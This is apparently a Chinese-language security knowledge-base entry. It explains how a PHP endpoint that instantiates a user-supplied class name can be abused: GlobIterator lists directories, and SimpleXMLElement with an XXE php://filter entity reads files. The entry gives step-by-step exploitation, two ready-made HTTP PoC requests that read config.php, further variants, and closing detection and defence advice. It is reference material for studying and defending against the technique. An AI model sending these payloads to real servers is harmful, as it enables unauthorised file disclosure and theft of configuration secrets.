---
id: web-php-rce-class-exists-new-classname-builtin-instantiation
title: class_exists+new $classname($p1,$p2) 实例化任意 PHP 内置类：GlobIterator 列目录、SimpleXMLElement 走 php://filter XXE 读文件
type: scenario
domain: web
path: web/php/rce
technique: php-controlled-classname-new-builtin-class-instantiation-gadget
tags:
- php
- native-class
- class-exists
- instantiation
- globiterator
- simplexml
- xxe
- file-read
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1185
  verified_at: '2026-12-13T19:54:56+08:00'
  notes: 已对照原文与图片核对 class_exists+new 内置类与 GlobIterator/SimpleXMLElement payload；未复现
url: /docs/web/php/rce/web-php-rce-class-exists-new-classname-builtin-instantiation/
draft: false
kb_aliases:
- 实例化任意对象漏洞
- class_exists 任意类实例化
- GlobIterator 列目录
- SimpleXMLElement XXE 无回显读文件
- new $classname 利用
- 任意内置类 gadget
---

## 一句话结论

入口把用户参数当类名执行 `if (class_exists($name)) { $obj = new $name($param1, $param2); ... }` 时，攻击者可以直接实例化任意 PHP 内置类并控制前两个构造参数：`GlobIterator('./*.php', 0)` 枚举目录文件，`SimpleXMLElement('<?xml…SYSTEM "php://filter/read=convert.base64-encode/resource=目标文件"…>', 2)` 借外部实体把任意文件内容 Base64 读出。

## 原理

- `class_exists()` 对已定义的内置类返回 true 且不会调用自动加载器；用户控制类名即可选中任意内置类。`new $name($p1,$p2)` 再把两个可控参数交给该类的构造函数。
- `GlobIterator::__construct($pattern, $flags)`：第一个参数是 glob 模式，`foreach` 时返回匹配文件（`SplFileInfo`），可用于列目录找 flag/配置文件。
- `SimpleXMLElement::__construct($data, $options, $dataIsURL)`：`$options=2`（`LIBXML_NOENT` 替换实体），`$data` 直接内联 XML 字符串；XML 中声明 `<!DOCTYPE x [<!ENTITY e SYSTEM "php://filter/read=convert.base64-encode/resource=index.php">]><x>&e;</x>` 即可让 libxml 读取任意文件，实体内容进入解析结果，`var_dump`/`foreach` 输出 Base64 后解码。
- 若自动加载器只做空实现（如 `new NotFound()` 后 die），对内置类不触发，不影响利用；对自定义类名则可能被 autoload 拦截，因此该原语的利用面集中在内置类。
- 边界：类名被白名单限制、构造函数参数不可控、或 `disable_classes` 禁用相关类时失效；PHP 8 默认不加载外部实体，XXE 变体需旧环境或显式允许。

## 触发条件

- 代码把请求参数作为类名传给 `class_exists` 后 `new`，且构造参数（至少前两个）可控。
- 目标 PHP 保留所需内置类（GlobIterator、SimpleXMLElement 默认启用）。
- 对 XXE 变体：libxml 允许外部实体（PHP < 8 默认加载，或代码设置 `LIBXML_NOENT`）。

## 利用步骤

1. 确认入口形态：`?name=<类名>&param=<参数1>&param2=<参数2>` → `class_exists($name)` → `new $name($param,$param2)`。
2. 列目录：`name=GlobIterator&param=./*.php&param2=0`，页面 `var_dump`/`foreach` 输出当前目录文件列表。
3. 读文件：`name=SimpleXMLElement&param=<XML 带外部实体>&param2=2`，实体指向 `php://filter/read=convert.base64-encode/resource=<目标>`，从输出中取 Base64 解码。
4. 需要更多参数时观察构造函数签名，部分内置类（如 `SplFileObject`）可组合出文件读取/SSRF。

## PoC

```http
GET /index.php?name=GlobIterator&param=./*.php&param2=0 HTTP/1.1
Host: target
```

```http
GET /index.php?name=SimpleXMLElement&param=%3C?xml%20version=%221.0%22?%3E%3C!DOCTYPE%20x%20[%3C!ENTITY%20e%20SYSTEM%20%22php://filter/read=convert.base64-encode/resource=config.php%22%3E]%3E%3Cx%3E%26e;%3C/x%3E&param2=2 HTTP/1.1
Host: target
```

## 变体与关联

- 变体：`SplFileObject` 读文件、`DirectoryIterator` 遍历、`SoapClient` SSRF、`DOMDocument` 解析 XML；POP 链/反序列化中的 `new $class($arg)` 是同一原语的另一种到达方式。
- 关联：`class_exists` 触发 `__autoload` 直接 include 类名（任意文件包含）；`ReflectionClass::newInstanceArgs` 命名参数实例化（Shopware 链）。
- 防御：类名/参数固定白名单，禁止用户控制 `new $className`；`class_exists($name, false)` 不触发 autoload 也不阻止实例化，关键还是白名单。

## 检测与防御

- 检测：请求中出现 `name=GlobIterator`、`SimpleXMLElement`、`SplFileObject` 等内置类名；参数含 `php://filter`、`<!ENTITY`；页面输出目录列表或异常 Base64。
- 防御：不要把请求参数当类名；必须动态实例化时用允许类列表 + 参数类型校验；禁用不必要内置类（`disable_classes`）；升级 PHP 8 / 禁用外部实体。
